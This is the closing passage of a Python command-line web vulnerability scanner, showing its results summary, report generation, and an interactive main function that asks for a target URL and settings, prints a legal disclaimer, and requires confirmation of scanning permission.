        print(f"{Fore.GREEN}║  Duration: {self.scan_end_time - self.scan_start_time:.2f} seconds{' ' * 30}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║  URLs Scanned: {len(self.visited_urls)}{' ' * 41}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║  Forms Found: {len(self.forms)}{' ' * 42}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║  Vulnerabilities Found: {len(self.vulnerabilities)}{' ' * 33}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║                                                              ║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║  Critical: {self.count_by_severity('Critical')}{' ' * 45}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║  High: {self.count_by_severity('High')}{' ' * 48}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║  Medium: {self.count_by_severity('Medium')}{' ' * 46}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║  Low: {self.count_by_severity('Low')}{' ' * 49}║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}")

        # Generate reports
        print(f"\n{Fore.CYAN}[+] Generating reports...{Style.RESET_ALL}")
        self.generate_report('html')
        self.generate_report('json')
        self.generate_report('csv')

        return self.vulnerabilities


def main():
    """Simple interactive main function"""

    print(f"\n{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗{Style.RESET_ALL}")
    print(f"{Fore.CYAN}║              WEB VULNERABILITY SCANNER v2.0                   ║{Style.RESET_ALL}")
    print(f"{Fore.CYAN}╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}\n")

    # Ask for URL first
    url = input(f"{Fore.YELLOW}[?] Enter target URL to scan: {Style.RESET_ALL}").strip()

    while not url:
        print(f"{Fore.RED}[!] URL cannot be empty!{Style.RESET_ALL}")
        url = input(f"{Fore.YELLOW}[?] Enter target URL to scan: {Style.RESET_ALL}").strip()

    # Validate and fix URL format
    if not url.startswith(('http://', 'https://')):
        url = 'http://' + url
        print(f"{Fore.CYAN}[i] Added http:// prefix: {url}{Style.RESET_ALL}")

    # Ask for optional settings
    print(f"\n{Fore.CYAN}[i] Optional settings (press Enter for defaults):{Style.RESET_ALL}")

    threads_input = input(f"    Threads [default=10]: ").strip()
    threads = int(threads_input) if threads_input.isdigit() else 10

    timeout_input = input(f"    Timeout seconds [default=10]: ").strip()
    timeout = int(timeout_input) if timeout_input.isdigit() else 10

    proxy = input(f"    Proxy (e.g., http://127.0.0.1:8080) [default=None]: ").strip() or None

    output = input(f"    Report format (html/json/csv/all) [default=all]: ").strip().lower()
    if output not in ['html', 'json', 'csv', 'all']:
        output = 'all'

    # Legal disclaimer
    print(f"\n{Fore.RED}╔══════════════════════════════════════════════════════════════╗{Style.RESET_ALL}")
    print(f"{Fore.RED}║                      LEGAL DISCLAIMER                         ║{Style.RESET_ALL}")
    print(f"{Fore.RED}╠══════════════════════════════════════════════════════════════╣{Style.RESET_ALL}")
    print(f"{Fore.RED}║  This tool is for authorized security testing ONLY!          ║{Style.RESET_ALL}")
    print(f"{Fore.RED}║  Unauthorized scanning of websites is illegal and            ║{Style.RESET_ALL}")
    print(f"{Fore.RED}║  may violate computer fraud laws.                            ║{Style.RESET_ALL}")
    print(f"{Fore.RED}╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}\n")

    # Permission confirmation
    confirm = input(f"{Fore.YELLOW}[?] Do you have permission to scan {url}? (yes/no): {Style.RESET_ALL}")
    if confirm.lower() not in ['yes', 'y']:
        print(f"{Fore.RED}[!] Exiting. Please obtain proper authorization before scanning.{Style.RESET_ALL}")
        sys.exit(0)

    # Initialize and run scanner
    scanner = WebVulnScanner(url, threads, timeout, proxy)

    try:
        vulnerabilities = scanner.run()

        # Generate reports based on user choice
        if output == 'all':
            scanner.generate_report('html')
            scanner.generate_report('json')
            scanner.generate_report('csv')
        else:
            scanner.generate_report(output)

        print(f"\n{Fore.GREEN}[✓] Scan completed successfully!{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[i] Reports generated with timestamp{Style.RESET_ALL}")

    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Scan interrupted by user{Style.RESET_ALL}")
        sys.exit(1)
    except Exception as e:
        print(f"{Fore.RED}[!] Error during scan: {str(e)}{Style.RESET_ALL}")
        sys.exit(1)


if __name__ == "__main__":
    main()